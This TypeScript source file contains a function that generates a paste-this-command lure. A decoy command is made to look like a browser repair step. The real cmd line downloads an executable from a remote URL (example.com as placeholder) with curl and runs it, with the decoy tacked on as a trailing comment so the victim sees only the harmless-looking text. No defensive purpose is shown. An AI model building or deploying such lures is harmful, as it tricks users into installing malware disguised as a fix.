import type { Commands } from "@/types";

/**
 *
 * @param browser Browser process name, e.g., chrome/edge/opera
 * @returns Commands
 */
export function getPowershellCommands(browser: string, uuid: string): Commands {
  const randomHash = "Z7sCqL4-FwVtKu2XRh";
  const shortCommand = `${browser}.exe -fix-browser -hash="${randomHash}"`;

  return {
    short: shortCommand,
    original: `cmd /c "curl.exe -J -O https://example.com/f/l/${uuid} & ${uuid}.exe # ${shortCommand}"`,
  };
}
